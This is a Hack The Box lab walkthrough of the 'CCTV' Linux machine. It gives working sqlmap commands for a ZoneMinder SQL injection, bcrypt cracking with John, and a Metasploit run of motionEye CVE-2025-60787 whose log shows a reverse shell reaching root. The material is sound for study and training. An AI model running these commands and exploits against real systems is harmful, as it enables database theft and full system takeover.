---
title: "HTB CCTV: Linux Machine Writeup"
date: 2026-03-08 00:00:00 +0530
categories: [Walkthroughs]
tags: [htb, linux, walkthrough, privilege-escalation, cve-2025-60787, zoneminder, sql-injection, motioneye, bcrypt, docker, tcpdump, ssh, nmap, rustscan]
description: "HTB CCTV Linux machine writeup :  enumeration, ZoneMinder SQL injection, bcrypt hash cracking, motionEye CVE-2025-60787 authenticated RCE privilege escalation to root."
image:
  path: /assets/img/posts/htb-cctv/cover.png
  alt: HTB CCTV cover image
---

> Machine: [CCTV](https://app.hackthebox.com/machines/CCTV) (HTB Linux)
> Notion: [CCTV](https://app.notion.com/p/31dce541ac89800e8a14f7a5b6290760)

## Difficulty: Easy

## Enumeration

### Rustscan

```text
rustscan -a cctv.htb -- -sVC -T4 -A
```

```text
Open 10.129.2.44:22
Open 10.129.2.44:80
```

### Nmap

```text
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 9.6p1 Ubuntu 3ubuntu13.14 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 76:1d:73:98:fa:05:f7:0b:04:c2:3b:c4:7d:e6:db:4a (ECDSA)
|_ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBDZ15GCLPzC4gTM0nqzpUbr/2L77bM1C9sbBecivQPX/KcKvJrP88peCJXwTug7T/EORHr7M7JeHtMQJ6hYihFA=
80/tcp open  http    syn-ack ttl 63 Apache httpd 2.4.58
|_http-title: SecureVision CCTV & Security Solutions
| http-methods:
|_  Supported Methods: OPTIONS HEAD GET POST
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 : 5.19, MikroTik RouterOS 7.2 : 7.5 (Linux 5.6.3)
TCP/IP fingerprint:
OS:SCAN(V=7.95%E=4%D=3/8%OT=22%CT=%CU=44046%PV=Y%DS=2%DC=T%G=N%TM=69AD309E%
OS:P=x86_64-pc-linux-gnu)SEQ(SP=100%GCD=1%ISR=10D%TI=Z%CI=Z%II=I%TS=A)OPS(O
OS:1=M552ST11NW7%O2=M552ST11NW7%O3=M552NNT11NW7%O4=M552ST11NW7%O5=M552ST11N
OS:W7%O6=M552ST11)WIN(W1=FE88%W2=FE88%W3=FE88%W4=FE88%W5=FE88%W6=FE88)ECN(R
OS:=Y%DF=Y%T=40%W=FAF0%O=M552NNSNW7%CC=Y%Q=)T1(R=Y%DF=Y%T=40%S=O%A=S+%F=AS%
OS:RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)T5(R=Y
OS:%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)T6(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR
OS:%O=%RD=0%Q=)T7(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)U1(R=Y%DF=N%T=
OS:40%IPL=164%UN=0%RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=Y%DFI=N%T=40%CD=S

Uptime guess: 23.595 days (since Thu Feb 12 23:31:20 2026)
Network Distance: 2 hops
TCP Sequence Prediction: Difficulty=256 (Good luck!)
IP ID Sequence Generation: All zeros
Service Info: Host: default; OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 80/tcp)
HOP RTT       ADDRESS
1   242.17 ms 10.10.14.1
2   242.79 ms cctv.htb (10.129.2.44)
```

### Web Enumeration

The main site (port 80) presents a "SecureVision CCTV & Security Solutions" landing page.

![CCTV screenshot 1](/assets/img/posts/htb-cctv/cctv-01.png)

![CCTV screenshot 2](/assets/img/posts/htb-cctv/cctv-02.png)

![CCTV screenshot 2](/assets/img/posts/htb-cctv/cctv-03.png)

![CCTV screenshot 3](/assets/img/posts/htb-cctv/cctv-04.png)

The site runs **ZoneMinder** - a free, open-source CCTV surveillance software. The web interface is accessible at `/zm/`.

### ZoneMinder SQL Injection (CVE-2025-xxxxx / GHSA-qm8h-3xvf-m7j3)

The ZoneMinder instance is vulnerable to SQL injection in the `tid` parameter of the event removal endpoint.

Reference: [ZoneMinder Security Advisory](https://github.com/ZoneMinder/zoneminder/security/advisories/GHSA-qm8h-3xvf-m7j3)

```text
sqlmap -u 'http://cctv.htb/zm/index.php?view=request&request=event&action=removetag&tid=1' --cookie="zmSkin=classic; zmCSS=base; ZMSESSID=d4r9m0kgaoh894pfib2i6opp4l" --dbms=mysql --risk=3 --level=3 -a --dump-all
```


```text
sqlmap --url 'http://cctv.htb/zm/?view=request&request=event&action=removetag&tid=1' \
  --cookie "zmSkin=classic; zmCSS=base; ZMSESSID=f3jvvpnsr62927f092f9j5mhfu" \
  -p tid \
  --dbms=mysql \
  --batch --threads=6 -D zm -T Users -C Password --where="Username='mark'" --dump --time-sec=3
```

```text
ejKcuTv5bKNexXOgLyQaok0hq07LW7AJ/QNqZolbXKfFG.
Database: zm
Table: Users
[1 entry]
+--------------------------------------------------------------+
| Password                                                     |
+--------------------------------------------------------------+
| $2y$10$prZGnazejKcuTv5bKNexXOgLyQaok0hq07LW7AJ/QNqZolbXKfFG. |
+--------------------------------------------------------------+
```

![CCTV screenshot 5](/assets/img/posts/htb-cctv/cctv-05.png)

### Hash Cracking: bcrypt

The password hash is bcrypt (`$2y$10$...`). Cracking with John the Ripper:

```text
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

```
opensesame       (?)
1g 0:00:00:46 DONE (2026-03-08 16:00) 0.02133g/s 127.8p/s 127.8c/s 127.8C/s cristhian..benben
```

Password cracked: **opensesame**

### SSH as mark

```bash
ssh mark@cctv.htb
### Password: opensesame
```

### Internal Enumeration

```bash
mark@cctv:~$ ss -tulpn
### Ports: 22, 80, 8554, 8765, 8888, 9081, 7999, etc.
```

### motionEye (port 8765)

Port 8765 runs **motionEye** version 0.43.1b4 - a web frontend for the motion daemon.

```bash
curl -I 127.0.0.1:8765
HTTP/1.1 200 OK
Server: motionEye/0.43.1b4
```

![CCTV screenshot 6](/assets/img/posts/htb-cctv/cctv-06.png)

### motionEye CVE-2025-60787: Authenticated RCE

The motionEye version 0.43.1b4 is vulnerable to **CVE-2025-60787** - an authenticated Remote Code Execution via camera configuration.

Reference: [Rapid7 CVE-2025-60787](https://www.rapid7.com/db/modules/exploit/linux/http/motioneye_auth_rce_cve_2025_60787/)

The vulnerability allows an authenticated user to add a malicious camera configuration that executes arbitrary commands as root (motionEye runs as root).

```bash
use exploit/linux/http/motioneye_auth_rce_cve_2025_60787
```

![CCTV screenshot 7](/assets/img/posts/htb-cctv/cctv-07.png)

```text
msf exploit(linux/http/motioneye_auth_rce_cve_2025_60787) > run
[*] Started reverse TCP handler on 10.10.14.152:4444
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target appears to be vulnerable. Detected version 0.43.1b4, which is vulnerable
[*] Adding malicious camera...
[+] Camera successfully added
[*] Setting up exploit...
[+] Exploit setup complete
[*] Triggering exploit...
[+] Exploit triggered, waiting for session...
[*] Command shell session 1 opened (10.10.14.152:4444 -> 10.129.3.41:56066) at 2026-03-09 13:16:24 +0530
[*] Removing camera
[+] Camera removed successfully

id
uid=0(root) gid=0(root) groups=0(root)
```

![CCTV screenshot 8](/assets/img/posts/htb-cctv/cctv-08.png)

PWNED!